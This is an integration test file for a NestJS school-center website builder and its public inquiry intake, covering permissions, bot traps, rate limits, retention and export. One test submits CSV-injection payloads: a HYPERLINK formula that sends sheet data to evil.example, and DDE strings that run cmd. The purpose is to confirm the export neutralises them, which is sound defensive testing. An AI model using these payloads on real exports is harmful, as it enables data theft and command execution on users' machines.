/**
 * A5 over HTTP (a real Nest server with the real global guards — route kind, throttler, JWT, «اشتراك المركز» access,
 * @Can — and two registered centers on throw-away `a5` databases; a test middleware stands in for the tenancy one):
 *  - permissions: the admin edits and publishes; the secretary works the inquiries (engine list / read / update, the
 *    prefill) and nothing of the builder; a teacher gets nothing — not even with a custom role granting site:edit
 *    (teacher-limited); the accountant gets nothing;
 *  - a read_only center: the builder's reads stay open, every write is refused (402 subscription_read_only), and the
 *    public intake still receives requests;
 *  - the inquiry intake: JSON and the no-JS form (303); consent required; a foreign Origin refused; the honeypot and a
 *    too-fast time trap answer EXACTLY like a success and store nothing; an expired one is refused; the limits are
 *    counted in the database — they survive a restart (a new server) — per center ("per host") and per phone, and both
 *    limits answer identically; a course is named by its public slug; `inquiry.new` reaches site-inquiry:read holders
 *    (never the teacher) and the badge counts it; closing sets closed_at; the retention purge.
 */
import '../cms/cms-test-env.js';
import 'reflect-metadata';
import type { AddressInfo } from 'node:net';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import { APP_FILTER } from '@nestjs/core';
import { Test } from '@nestjs/testing';
import type { NestExpressApplication } from '@nestjs/platform-express';
import { JwtService } from '@nestjs/jwt';
import { sql } from 'drizzle-orm';
import { API, cmsRevTag, type CenterSiteSettingsDto, type NavBadges } from '@ecms/shared';
import { AuthModule } from '../../src/auth/auth.module.js';
import { TokenService } from '../../src/auth/token.service.js';
import { CenterSiteModule } from '../../src/cms/center/center-site.module.js';
import { CENTER_HOURLY_CAP, CENTER_HOURLY_STORE_CAP, limitAddress, purgeOldInquiries } from '../../src/cms/center/inquiries.service.js';
import { issueFormToken } from '../../src/commerce/common/form-guard.js';
import { AllExceptionsFilter } from '../../src/core/http/all-exceptions.filter.js';
import { configureApp } from '../../src/core/http/app-setup.js';
import { runWithContext, type ReqCtx } from '../../src/core/tenancy/tenant-context.js';
import { NotificationsModule } from '../../src/modules/notifications/notifications.module.js';
import { RegistryModule } from '../../src/registry/registry.module.js';
import { openSiteTestEnv, centerCtx, mkGroup, type Center } from './fixtures.js';

const env = await openSiteTestEnv(2);
const [c1, c2] = env.centers as [Center, Center];
const tokens = new TokenService(new JwtService({ secret: process.env['JWT_SECRET'] }));

let app: NestExpressApplication | undefined;
let base = '';

interface Res { status: number; json: unknown; headers: Headers }
async function call(method: string, path: string, o: { token?: string; body?: unknown; center?: 1 | 2; ip?: string; headers?: Record<string, string>; form?: Record<string, string> } = {}): Promise<Res> {
  const headers: Record<string, string> = { 'x-a5-center': String(o.center ?? 1), ...(o.headers ?? {}) };
  if (o.token) headers['authorization'] = `Bearer ${o.token}`;
  if (o.ip) headers['x-forwarded-for'] = o.ip;
  let body: string | undefined;
  if (o.form) {
    headers['content-type'] = 'application/x-www-form-urlencoded';
    body = new URLSearchParams(o.form).toString();
  } else if (o.body !== undefined) {
    headers['content-type'] = 'application/json';
    body = JSON.stringify(o.body);
  }
  const res = await fetch(base + path, { method, headers, body, redirect: 'manual' });
  const text = await res.text();
  let json: unknown = text;
  try {
    json = text ? JSON.parse(text) : null;
  } catch { /* not JSON */ }
  return { status: res.status, json, headers: res.headers };
}
const code = (r: Res) => (r.json as { code?: string } | null)?.code;

async function startApp(): Promise<void> {
  const moduleRef = await Test.createTestingModule({
    imports: [AuthModule, RegistryModule, NotificationsModule, CenterSiteModule],
    providers: [{ provide: APP_FILTER, useClass: AllExceptionsFilter }],
  }).compile();
  app = moduleRef.createNestApplication<NestExpressApplication>({ logger: false });
  app.use((req: { ecms?: ReqCtx; ip?: string; header(n: string): string | undefined }, _res: unknown, next: () => void) => {
    const center = req.header('x-a5-center') === '2' ? c2 : c1;
    const c = { ...centerCtx(env, center), ip: req.ip };
    req.ecms = c;
    runWithContext(c, next);
  });
  configureApp(app);
  await app.listen(0, '127.0.0.1');
  base = `http://127.0.0.1:${(app.getHttpServer().address() as AddressInfo).port}`;
}

const tok: Record<string, string> = {};
let seq = 0;
const phone = () => `0101${String(1_000_000 + ++seq).slice(-7)}`;
/** A JSON request as site.js posts it: with a time-trap token fetched 10 s before (the JSON intake requires one). */
const inquiry = (o: Record<string, unknown> = {}) => ({
  kind: 'registration', studentName: 'يوسف أحمد', guardianName: 'أحمد علي', phone: phone(), lang: 'ar', consent: true, sourcePath: '/register',
  formToken: issueFormToken(new Date(Date.now() - 10_000)), ...o,
});
const rowsCount = async (c: Center) => Number(((await c.db.execute(sql`select count(*)::int as n from site_inquiries`)).rows[0] as { n: number }).n);

/** Whether a center's public site is live (site_publications.published): the intake is open only then. */
async function setPublished(c: Center, published: boolean): Promise<void> {
  await env.platform.execute(sql`
    insert into site_publications (tenant_id, version, published, payload) values (${c.tenant.id}, 1, ${published}, '{}'::jsonb)
    on conflict (tenant_id) do update set published = excluded.published`);
}

beforeAll(async () => {
  if (!env.up) return;
  for (const [k, u] of Object.entries(c1.users)) tok[k] = await tokens.signAccess(u.id, 0, `t:${c1.tenant.id}`);
  // the second center's site is live from the start (the first one publishes its own in the first test)
  await setPublished(c2, true);
  await startApp();
});

afterAll(async () => {
  c1.tenant.access = 'full';
  await app?.close().catch(() => undefined);
  await env.end();
});

describe.skipIf(!env.up)('A5 center site over HTTP', () => {
  it('permissions: admin edits and publishes; secretary, teacher, a teacher with site:edit, accountant do not', async () => {
    const st = await call('GET', API.website.status, { token: tok['admin'] });
    expect(st.status, JSON.stringify(st.json)).toBe(200);
    const starter = await call('POST', API.website.starter, { token: tok['admin'], body: { themeKey: 'fresh' } });
    expect(starter.status, JSON.stringify(starter.json)).toBe(200);
    const s = (await call('GET', API.website.settings, { token: tok['admin'] })).json as CenterSiteSettingsDto;
    const saved = await call('PUT', API.website.settings, { token: tok['admin'], body: { enabled: true }, headers: { 'if-match': cmsRevTag(s.draftRev) } });
    expect(saved.status, JSON.stringify(saved.json)).toBe(200);
    const noIfMatch = await call('PUT', API.website.settings, { token: tok['admin'], body: { showSeats: false } });
    expect([noIfMatch.status, code(noIfMatch)]).toEqual([428, 'cms_if_match_required']);
    const pages = (await call('GET', API.website.pages, { token: tok['admin'] })).json as { id: number; kind: string; draftRev: number }[];
    const home = pages.find((p) => p.kind === 'home')!;
    const pub = await call('POST', API.website.pagePublish(home.id), { token: tok['admin'], body: { draftRev: home.draftRev } });
    expect(pub.status, JSON.stringify(pub.json)).toBe(200);
    expect(pub.json).toMatchObject({ versionNo: 1, siteVersion: 1 });
    const preview = await call('POST', API.website.pagePreviewToken(home.id), { token: tok['admin'] });
    expect(preview.status).toBe(200);
    expect((preview.json as { url: string }).url).toMatch(/^\/__preview\//);

    for (const who of ['secretary', 'teacher', 'webTeacher', 'accountant'] as const) {
      for (const [m, p, body] of [
        ['GET', API.website.status, undefined], ['GET', API.website.pages, undefined], ['PUT', API.website.settings, { showFees: true }],
        ['POST', API.website.publish, {}], ['POST', API.website.pagePublish(home.id), { draftRev: 1 }], ['GET', API.website.teachers, undefined],
      ] as const) {
        const r = await call(m, p, { token: tok[who], body, headers: { 'if-match': '"1"' } });
        expect(r.status, `${who} ${m} ${p}`).toBe(403);
      }
    }
    // the teacher tab needs teacher:update too (the owner has everything)
    expect((await call('PUT', API.website.teacher(c1.teacherId), { token: tok['owner'], body: { visible: false } })).status).toBe(200);
  });

  it('a read_only center: reads open, writes 402, the intake still receives', async () => {
    c1.tenant.access = 'read_only';
    try {
      expect((await call('GET', API.website.status, { token: tok['admin'] })).status).toBe(200);
      expect((await call('GET', API.website.pages, { token: tok['admin'] })).status).toBe(200);
      const s = (await call('GET', API.website.settings, { token: tok['admin'] })).json as CenterSiteSettingsDto;
      for (const [m, p, body] of [
        ['PUT', API.website.settings, { showFees: true }], ['POST', API.website.publish, {}], ['POST', API.website.starter, { themeKey: 'signal' }],
        ['POST', API.website.pages, { kind: 'custom', slug: 'x', title: { ar: 'س', en: '' } }],
      ] as const) {
        const r = await call(m, p, { token: tok['admin'], body, headers: { 'if-match': cmsRevTag(s.draftRev) } });
        expect([r.status, code(r)], `${m} ${p}`).toEqual([402, 'subscription_read_only']);
      }
      const r = await call('POST', API.publicSite.inquiries, { body: inquiry(), ip: '203.0.113.50' });
      expect(r.status, JSON.stringify(r.json)).toBe(200);
    } finally {
      c1.tenant.access = 'full';
    }
  });

  it('the intake stores a request, notifies site-inquiry:read holders (not the teacher) and counts it on the badge', async () => {
    const group = await mkGroup(c1, { capacity: 12 });
    await c1.db.execute(sql`insert into group_public (group_id, visible, slug) values (${group}, true, 'chem-a5')`);
    const before = await rowsCount(c1);
    const ok = await call('POST', API.publicSite.inquiries, {
      body: inquiry({ studentName: 'منى <b>سامي</b>', courseSlug: 'chem-a5', message: 'أريد الاشتراك\nفي مجموعة السبت', utm: { source: 'facebook' } }), ip: '203.0.113.10',
    });
    expect(ok.status, JSON.stringify(ok.json)).toBe(200);
    expect(ok.json).toEqual({ ok: true });
    expect(await rowsCount(c1)).toBe(before + 1);
    const row = (await c1.db.execute(sql`select * from site_inquiries order by id desc limit 1`)).rows[0] as Record<string, unknown>;
    expect(row).toMatchObject({ kind: 'registration', status: 'new', student_name: 'منى bسامي/b', group_id: group, grade_id: c1.gradeIds[1], subject_id: c1.subjectIds[0], lang: 'ar' });
    expect(row['ip_hash']).toMatch(/^[0-9a-f]{64}$/);
    expect(String(row['phone_e164'])).toMatch(/^\+201/);
    const id = Number(row['id']);
    const receivers = (await c1.db.execute(sql`
      select r.user_id as id from notification_receipts r join notifications n on n.id = r.notification_id
      where n.kind = 'inquiry.new' and (n.params ->> 'inquiryId')::int = ${id}`)).rows.map((x) => Number((x as { id: number }).id)).sort();
    expect(receivers).toEqual([c1.users.owner.id, c1.users.admin.id, c1.users.secretary.id].sort());
    const badges = (await call('GET', '/api/notifications/badges', { token: tok['secretary'] })).json as NavBadges;
    expect(badges.inquiriesNew).toBeGreaterThanOrEqual(1);
    expect(((await call('GET', '/api/notifications/badges', { token: tok['teacher'] })).json as NavBadges).inquiriesNew).toBeUndefined();

    // the inbox: the engine list for the secretary, nothing for the teacher; the prefill; closing
    const list = await call('POST', API.search('site-inquiry'), { token: tok['secretary'], body: { limit: 50, fields: ['id', 'studentName', 'status'] } });
    expect(list.status, JSON.stringify(list.json)).toBe(200);
    expect((list.json as { records: { id: number }[] }).records.map((r) => r.id)).toContain(id);
    expect((await call('POST', API.search('site-inquiry'), { token: tok['teacher'], body: { limit: 5, fields: ['id'] } })).status).toBe(403);
    const prefill = await call('GET', `/api/website/inquiries/${id}/prefill`, { token: tok['secretary'] });
    expect(prefill.status, JSON.stringify(prefill.json)).toBe(200);
    expect(prefill.json).toMatchObject({
      inquiryId: id, groupId: group, subjectId: c1.subjectIds[0],
      values: { nameAr: 'منى bسامي/b', guardianName: 'أحمد علي', gradeId: c1.gradeIds[1], source: 'other', phone: row['phone_e164'] },
    });
    expect((await call('GET', `/api/website/inquiries/${id}/prefill`, { token: tok['webTeacher'] })).status).toBe(403);
    const closed = await call('PATCH', API.record('site-inquiry', id), { token: tok['secretary'], body: { status: 'closed', notes: 'تم الرد' } });
    expect(closed.status, JSON.stringify(closed.json)).toBe(200);
    const after = (await c1.db.execute(sql`select status, closed_at from site_inquiries where id = ${id}`)).rows[0] as { status: string; closed_at: Date | null };
    expect(after.status).toBe('closed');
    expect(after.closed_at).not.toBeNull();
    // still closed after another edit: the closing date stays
    await call('PATCH', API.record('site-inquiry', id), { token: tok['secretary'], body: { status: 'closed', notes: 'تم الرد مرة أخرى' } });
    const again = (await c1.db.execute(sql`select closed_at from site_inquiries where id = ${id}`)).rows[0] as { closed_at: Date };
    expect(new Date(again.closed_at).getTime()).toBe(new Date(after.closed_at!).getTime());
    // the retention: untouched for more than 12 months → purged
    await c1.db.execute(sql`update site_inquiries set updated_at = now() - interval '13 months' where id = ${id}`);
    expect(await runWithContext(centerCtx(env, c1), () => purgeOldInquiries(c1.db))).toBe(1);
    expect(await rowsCount(c1)).toBe(before);
  });

  it('the retention (docs/PRIVACY.md R19): ANY request 12 months after its last update — new, contacted, closed alike; a newer one stays', async () => {
    const before = await rowsCount(c1);
    const ins = await c1.db.execute(sql`
      insert into site_inquiries (kind, status, student_name, phone_e164, consent, updated_at, closed_at) values
        ('inquiry', 'new', 'طلب لم يُرد عليه', '+201000000101', '{}'::jsonb, now() - interval '13 months', null),
        ('inquiry', 'contacted', 'طلب تم التواصل فيه', '+201000000102', '{}'::jsonb, now() - interval '12 months 1 day', null),
        ('registration', 'enrolled', 'طلب تم التسجيل منه', '+201000000103', '{}'::jsonb, now() - interval '400 days', null),
        ('inquiry', 'closed', 'طلب مغلق قديم', '+201000000104', '{}'::jsonb, now() - interval '13 months', now() - interval '13 months'),
        ('inquiry', 'new', 'طلب حديث', '+201000000105', '{}'::jsonb, now() - interval '11 months', null),
        ('inquiry', 'closed', 'طلب أغلق منذ عام وعُدّل حديثًا', '+201000000106', '{}'::jsonb, now() - interval '1 month', now() - interval '13 months')
      returning id`);
    const ids = ins.rows.map((r) => Number((r as { id: number }).id));
    expect(await runWithContext(centerCtx(env, c1), () => purgeOldInquiries(c1.db))).toBe(4);
    const left = (await c1.db.execute(sql`select id from site_inquiries where id = any(${`{${ids.join(',')}}`}::int[]) order by id`)).rows.map((r) => Number((r as { id: number }).id));
    expect(left).toEqual([ids[4], ids[5]]);
    expect(await rowsCount(c1)).toBe(before + 2);
  });

  it('bots get the success answer and nothing is stored; an expired form is refused; consent and Origin are checked', async () => {
    const real = await call('POST', API.publicSite.inquiries, { body: inquiry(), ip: '203.0.113.20' });
    const before = await rowsCount(c1);
    const honeypot = await call('POST', API.publicSite.inquiries, { body: inquiry({ website: 'http://spam.example' }), ip: '203.0.113.21' });
    const tooFast = await call('POST', API.publicSite.inquiries, { body: inquiry({ formToken: issueFormToken(new Date()) }), ip: '203.0.113.22' });
    const forged = await call('POST', API.publicSite.inquiries, { body: inquiry({ formToken: 'v1.1700000000.AAAAAAAAAAAA.00000000000000000000000000000000' }), ip: '203.0.113.23' });
    for (const bot of [honeypot, tooFast, forged]) expect([bot.status, bot.json]).toEqual([real.status, real.json]);
    expect(await rowsCount(c1)).toBe(before);
    const expired = await call('POST', API.publicSite.inquiries, { body: inquiry({ formToken: issueFormToken(new Date(Date.now() - 3 * 3600_000)) }), ip: '203.0.113.24' });
    expect([expired.status, code(expired)]).toEqual([400, 'form_rejected']);
    const timed = await call('POST', API.publicSite.inquiries, { body: inquiry({ formToken: issueFormToken(new Date(Date.now() - 10_000)) }), ip: '203.0.113.25' });
    expect(timed.status).toBe(200);
    // the JSON intake requires the time trap (site.js always fetches one, and posts once more with a fresh one on this
    // answer); only the no-JS form post comes without one
    const { formToken: _none, ...tokenless } = inquiry();
    const missing = await call('POST', API.publicSite.inquiries, { body: tokenless, ip: '203.0.113.28' });
    expect([missing.status, code(missing)]).toEqual([400, 'form_rejected']);
    expect((missing.json as { details?: { reason?: string } }).details?.reason).toBe('missing');
    const empty = await call('POST', API.publicSite.inquiries, { body: inquiry({ formToken: '' }), ip: '203.0.113.29' });
    expect([empty.status, code(empty)]).toEqual([400, 'form_rejected']);
    const noConsent = await call('POST', API.publicSite.inquiries, { body: inquiry({ consent: false }), ip: '203.0.113.26' });
    expect([noConsent.status, code(noConsent)]).toEqual([422, 'inquiry_invalid']);
    const badPhone = await call('POST', API.publicSite.inquiries, { body: inquiry({ phone: '12345' }), ip: '203.0.113.26' });
    expect([badPhone.status, code(badPhone)]).toEqual([422, 'inquiry_invalid']);
    const foreign = await call('POST', API.publicSite.inquiries, { body: inquiry(), ip: '203.0.113.27', headers: { origin: 'https://evil.example' } });
    expect([foreign.status, code(foreign)]).toEqual([403, 'inquiry_origin']);
    expect(await rowsCount(c1)).toBe(before + 1); // only the timed one
  });

  it('limits are counted in the database: per center and IP, per phone, identical answers, they survive a restart', async () => {
    const ip = '198.51.100.7';
    for (let i = 0; i < 5; i++) expect((await call('POST', API.publicSite.inquiries, { body: inquiry(), ip })).status).toBe(200);
    const ipLimited = await call('POST', API.publicSite.inquiries, { body: inquiry(), ip });
    expect([ipLimited.status, code(ipLimited)]).toEqual([429, 'inquiry_rate_limited']);
    // another center ("another host"): its own count
    expect((await call('POST', API.publicSite.inquiries, { body: inquiry(), ip, center: 2 })).status).toBe(200);

    const same = phone();
    for (let i = 0; i < 3; i++) expect((await call('POST', API.publicSite.inquiries, { body: inquiry({ phone: same }), ip: `198.51.100.${20 + i}` })).status).toBe(200);
    const phoneLimited = await call('POST', API.publicSite.inquiries, { body: inquiry({ phone: same }), ip: '198.51.100.30' });
    expect([phoneLimited.status, phoneLimited.json]).toEqual([ipLimited.status, ipLimited.json]); // which limit is not told

    // a restart: a new server, the same database → the same answers
    await app!.close();
    await startApp();
    expect((await call('POST', API.publicSite.inquiries, { body: inquiry(), ip })).status).toBe(429);
    expect((await call('POST', API.publicSite.inquiries, { body: inquiry({ phone: same }), ip: '198.51.100.31' })).status).toBe(429);
  });

  it('a flood from many addresses: past the center’s hourly cap requests are kept as spam, unannounced, same answer', async () => {
    await c2.db.execute(sql`
      insert into site_inquiries (kind, student_name, phone_e164, consent, ip_hash)
      select 'inquiry', 'زائر ' || g, '+2010' || lpad(g::text, 8, '0'), '{}'::jsonb, md5(g::text) from generate_series(1, ${CENTER_HOURLY_CAP}) g`);
    const r = await call('POST', API.publicSite.inquiries, { body: inquiry(), ip: '192.0.2.99', center: 2 });
    expect([r.status, r.json]).toEqual([200, { ok: true }]);
    const row = (await c2.db.execute(sql`select id, status, closed_at from site_inquiries order by id desc limit 1`)).rows[0] as { id: number; status: string; closed_at: Date | null };
    expect(row.status).toBe('spam');
    expect(row.closed_at).not.toBeNull();
    const notified = (await c2.db.execute(sql`select count(*)::int as n from notifications where kind = 'inquiry.new' and (params ->> 'inquiryId')::int = ${row.id}`)).rows[0] as { n: number };
    expect(notified.n).toBe(0);
  });

  it('a flood past the storage cap stores nothing more: the table cannot be grown without bound (same answer)', async () => {
    // per-address and per-phone limits do not bound a flood from many addresses (an IPv6 /48 holds 65 536 /64s) with
    // random valid mobiles: past the hourly cap rows are kept as «غير جاد», and past CENTER_HOURLY_STORE_CAP none are kept
    await c2.db.execute(sql`
      insert into site_inquiries (kind, status, closed_at, student_name, phone_e164, consent, ip_hash)
      select 'inquiry', 'spam', now(), 'زائر ' || g, '+2011' || lpad(g::text, 8, '0'), '{}'::jsonb, md5('s' || g::text)
      from generate_series(1, ${CENTER_HOURLY_STORE_CAP}) g`);
    const before = await rowsCount(c2);
    const r = await call('POST', API.publicSite.inquiries, { body: inquiry(), ip: '2001:db8:77:1::5', center: 2 });
    expect([r.status, r.json]).toEqual([200, { ok: true }]);
    expect(await rowsCount(c2)).toBe(before);
    await c2.db.execute(sql`delete from site_inquiries where ip_hash like '%' and student_name like 'زائر %' and phone_e164 like '+2011%'`);
  });

  it('the per-address limit counts an IPv6 address by its /64', () => {
    expect(limitAddress('2001:db8:1:2:aaaa::1')).toBe('2001:db8:1:2::/64');
    expect(limitAddress('2001:db8:1:2:bbbb:cccc:dddd:eeee')).toBe('2001:db8:1:2::/64');
    expect(limitAddress('2001:db8::1')).toBe('2001:db8:0:0::/64');
    expect(limitAddress('fe80::1%eth0')).toBe('fe80:0:0:0::/64');
    expect(limitAddress('::ffff:203.0.113.5')).toBe('203.0.113.5');
    expect(limitAddress('203.0.113.5')).toBe('203.0.113.5');
    expect(limitAddress(null)).toBeNull();
  });

  it('the no-JS form answers 303 back to its page', async () => {
    // no time-trap token: a page without script cannot fetch one, and the form post is stored without it
    const form = { kind: 'inquiry', studentName: 'كريم حسن', phone: phone(), consent: 'on', sourcePath: '/contact?x=1#f', lang: 'ar' };
    const before = await rowsCount(c1);
    const sent = await call('POST', API.publicSite.inquiriesForm, { form, ip: '192.0.2.40' });
    expect(sent.status).toBe(303);
    expect(sent.headers.get('location')).toBe('/contact?sent=1');
    expect(await rowsCount(c1)).toBe(before + 1);
    const stored = (await c1.db.execute(sql`select student_name from site_inquiries order by id desc limit 1`)).rows[0] as { student_name: string };
    expect(stored.student_name).toBe('كريم حسن');
    const invalid = await call('POST', API.publicSite.inquiriesForm, { form: { ...form, phone: phone(), consent: '' }, ip: '192.0.2.41' });
    expect(invalid.headers.get('location')).toBe('/contact?error=invalid');
    const offsite = await call('POST', API.publicSite.inquiriesForm, { form: { ...form, phone: phone(), sourcePath: '//evil.example/x' }, ip: '192.0.2.42' });
    expect(offsite.headers.get('location')).toBe('/contact?sent=1'); // never a redirect off the site
    const honeypot = await call('POST', API.publicSite.inquiriesForm, { form: { ...form, phone: phone(), website: 'x' }, ip: '192.0.2.43' });
    expect(honeypot.headers.get('location')).toBe('/contact?sent=1');
    const ip = '192.0.2.44';
    for (let i = 0; i < 5; i++) await call('POST', API.publicSite.inquiriesForm, { form: { ...form, phone: phone() }, ip });
    const limited = await call('POST', API.publicSite.inquiriesForm, { form: { ...form, phone: phone() }, ip });
    expect(limited.headers.get('location')).toBe('/contact?error=rate_limited');
  });

  it('the inbox export never hands a visitor\'s text to a spreadsheet as a formula (CSV injection)', async () => {
    // what anyone on the internet types into the form ends up in the front desk's export: a cell starting with = + - @
    // (or a tab / CR) is a formula to Excel / LibreOffice / Sheets (=HYPERLINK(…) exfiltrates the sheet, DDE runs commands)
    await setPublished(c1, true);
    const evil = { studentName: '=HYPERLINK("https://evil.example/?d="&B2,"اضغط")', guardianName: '@SUM(1+1)*cmd|\' /C calc\'!A0', message: '+cmd|\'/C notepad\'!A1\nثم -2+3' };
    const r = await call('POST', API.publicSite.inquiries, { body: inquiry(evil), ip: '192.0.2.160' });
    expect(r.status, JSON.stringify(r.json)).toBe(200);
    const id = Number(((await c1.db.execute(sql`select id from site_inquiries order by id desc limit 1`)).rows[0] as { id: number }).id);
    const res = await fetch(`${base}${API.export('site-inquiry')}`, {
      method: 'POST', headers: { 'x-a5-center': '1', authorization: `Bearer ${tok['admin']}`, 'content-type': 'application/json' },
      body: JSON.stringify({ ids: [id], fields: ['studentName', 'guardianName', 'message', 'phoneE164'], format: 'csv', lang: 'ar' }),
    });
    expect(res.status).toBe(200);
    const csv = (await res.text()).replace(/^﻿/, '');
    const cells = csv.split('\r\n')[1]!;
    // every cell of the row: none may start (after the CSV quote) with a formula character
    for (const cell of [...cells.matchAll(/(?:^|,)("(?:[^"]|"")*"|[^,]*)/g)].map((m) => m[1]!.replace(/^"|"$/g, ''))) {
      expect(cell, cells).not.toMatch(/^[=+@\t\r-](?!\d)/);
    }
    expect(cells, cells).toMatch(/,\+?\d{11,13}$/); // a phone number stays a number
  });

  it('a center whose website is not live takes no request: nothing stored, nobody notified (JSON and the no-JS form)', async () => {
    // a center that never published a site (or took it down) has no form anywhere: its host must not grow a public
    // write endpoint that notifies its staff (the Phase 3 invariant: such a center sees no change)
    await setPublished(c2, false);
    try {
      const rows = await rowsCount(c2);
      const notes = async () => Number(((await c2.db.execute(sql`select count(*)::int as n from notifications where kind = 'inquiry.new'`)).rows[0] as { n: number }).n);
      const notified = await notes();
      const json = await call('POST', API.publicSite.inquiries, { body: inquiry(), ip: '192.0.2.150', center: 2 });
      expect([json.status, code(json)], JSON.stringify(json.json)).toEqual([400, 'form_rejected']);
      expect((json.json as { details?: { reason?: string } }).details?.reason).toBe('site_off');
      const form = await call('POST', API.publicSite.inquiriesForm, {
        form: { kind: 'inquiry', studentName: 'كريم حسن', phone: phone(), consent: 'on', sourcePath: '/contact', lang: 'ar' }, ip: '192.0.2.151', center: 2,
      });
      expect([form.status, form.headers.get('location')]).toEqual([303, '/contact?error=rejected']);
      expect(await rowsCount(c2)).toBe(rows);
      expect(await notes()).toBe(notified);
      // a locked center (its site answers the 503 page) takes none either
      await setPublished(c2, true);
      c2.tenant.access = 'billing_only';
      const locked = await call('POST', API.publicSite.inquiries, { body: inquiry(), ip: '192.0.2.152', center: 2 });
      expect([locked.status, code(locked)]).toEqual([400, 'form_rejected']);
      expect(await rowsCount(c2)).toBe(rows);
    } finally {
      c2.tenant.access = 'full';
      await setPublished(c2, true);
    }
  });
});
